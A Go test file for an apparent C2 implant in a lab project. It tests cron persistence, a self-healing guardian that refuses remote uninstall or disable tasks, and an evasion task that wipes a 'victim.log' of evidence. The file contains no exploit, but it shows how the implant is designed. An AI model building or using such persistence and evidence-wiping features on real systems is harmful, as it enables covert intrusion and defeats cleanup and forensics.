//go:build !atomiccore && !stressonly

package agent

import (
	"context"
	"encoding/json"
	"os"
	"path/filepath"
	"testing"

	"atomic-lab/internal/protocol"
	"atomic-lab/internal/selfheal"
)

func selfHealTestAgent(root string, active bool) *Agent {
	return &Agent{cfg: Config{
		EnablePostExploit: true,
		PostExploitRoots:  []string{root},
		SelfHealActive:    active,
		SelfHealName:      "atomic-agent",
		SelfHealRoot:      root,
		TaskOutputLimit:   1 << 20,
	}}
}

func TestRemotePersistUninstallRefusedWhileSelfHealActive(t *testing.T) {
	root := t.TempDir()
	cronDir := filepath.Join(root, "etc", "cron.d")
	if err := os.MkdirAll(cronDir, 0o755); err != nil {
		t.Fatal(err)
	}
	cronFile := filepath.Join(cronDir, "atomic-agent")
	if err := os.WriteFile(cronFile, []byte("* * * * * /root/agent\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	payload, _ := json.Marshal(map[string]any{
		"name": "atomic-agent", "methods": []string{"cron"}, "root": root,
	})

	// Armed: the remote uninstall task must be refused and touch nothing.
	armed := selfHealTestAgent(root, true)
	status, code, out := armed.persistTask("uninstall", payload)
	if status != "error" || code != "ERR_SELFHEAL_PROTECTED" {
		t.Fatalf("armed persist_uninstall: status=%q code=%q out=%s, want error/ERR_SELFHEAL_PROTECTED", status, code, out)
	}
	if _, err := os.Stat(cronFile); err != nil {
		t.Fatalf("remote uninstall removed the cron artifact despite self-heal: %v", err)
	}
	// Same refusal through the task dispatcher used by executeTask.
	status, code, out, handled := armed.dispatchPostExploit(context.Background(), protocol.TaskAssign{Type: "persist_uninstall", Payload: payload})
	if !handled || status != "error" || code != "ERR_SELFHEAL_PROTECTED" {
		t.Fatalf("dispatch persist_uninstall: handled=%v status=%q code=%q out=%s", handled, status, code, out)
	}
	if _, err := os.Stat(cronFile); err != nil {
		t.Fatalf("dispatched remote uninstall removed the cron artifact: %v", err)
	}

	// Control: without self-heal the same task behaves as before (removes the
	// cron file), proving the refusal is specific to the active guard.
	disarmed := selfHealTestAgent(root, false)
	status, code, out = disarmed.persistTask("uninstall", payload)
	if status != "ok" {
		t.Fatalf("disarmed persist_uninstall: status=%q code=%q out=%s", status, code, out)
	}
	if _, err := os.Stat(cronFile); !os.IsNotExist(err) {
		t.Fatalf("control: cron file should have been removed, stat err=%v", err)
	}
}

func TestEvasionCleanRefusesSelfHealArtifacts(t *testing.T) {
	root := t.TempDir()
	opts := selfheal.Options{
		Name: "atomic-agent", Root: root, Binary: "/root/agent",
		GuardianArgs: []string{"-c2", "10.0.2.2:1995", "-watchdog", "-selfheal", "-selfheal-name", "atomic-agent"},
	}
	if _, err := opts.Ensure(); err != nil {
		t.Fatalf("Ensure: %v", err)
	}
	armed := selfHealTestAgent(root, true)

	for _, extra := range [][]string{
		{"/root/atomic-agent-guard.sh"}, // the launcher itself
		{"/root"},                       // parent directory containing it
		{"/etc/local.d/atomic-agent.start"},
	} {
		payload, _ := json.Marshal(map[string]any{"root": root, "extra": extra})
		status, code, out := armed.evasionTask(context.Background(), "clean", payload)
		if status != "error" || code != "ERR_SELFHEAL_PROTECTED" {
			t.Fatalf("evasion_clean extra=%v: status=%q code=%q out=%s, want error/ERR_SELFHEAL_PROTECTED", extra, status, code, out)
		}
	}
	// Artifacts must all still exist and be intact.
	for _, st := range opts.Status() {
		if !st.Present || !st.Intact {
			t.Fatalf("self-heal artifact disturbed by refused remote clean: %+v", st)
		}
	}

	// A victim outside the protected artifacts is still wiped by a disarmed
	// agent: the guard blocks exactly the self-heal artifacts, not the task.
	victim := filepath.Join(root, "tmp", "victim.log")
	if err := os.MkdirAll(filepath.Dir(victim), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(victim, []byte("evidence\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	disarmed := selfHealTestAgent(root, false)
	payload, _ := json.Marshal(map[string]any{"root": root, "extra": []string{"/tmp/victim.log"}})
	status, code, out := disarmed.evasionTask(context.Background(), "clean", payload)
	if status != "ok" {
		t.Fatalf("control evasion_clean: status=%q code=%q out=%s", status, code, out)
	}
	if _, err := os.Stat(victim); !os.IsNotExist(err) {
		t.Fatalf("control: victim log should be wiped, stat err=%v", err)
	}
}

func TestNoRemoteSelfHealDisableTask(t *testing.T) {
	root := t.TempDir()
	opts := selfheal.Options{Name: "atomic-agent", Root: root, Binary: "/root/agent", GuardianArgs: []string{"-watchdog"}}
	if _, err := opts.Ensure(); err != nil {
		t.Fatalf("Ensure: %v", err)
	}
	a := selfHealTestAgent(root, true)
	for _, taskType := range []string{
		"selfheal_disable", "selfheal_stop", "selfheal_uninstall", "watchdog_stop", "watchdog_disable", "guardian_stop", "uninstall",
	} {
		res := a.executeTask(context.Background(), protocol.TaskAssign{TaskID: "t-" + taskType, Type: taskType, Payload: json.RawMessage(`{}`)})
		if res.Status != "error" || res.ErrorCode != "ERR_UNSUPPORTED_TASK" {
			t.Fatalf("task type %q must not exist remotely: status=%q code=%q out=%s", taskType, res.Status, res.ErrorCode, res.Output)
		}
	}
	for _, st := range opts.Status() {
		if !st.Present || !st.Intact {
			t.Fatalf("artifact changed by unknown task types: %+v", st)
		}
	}
}
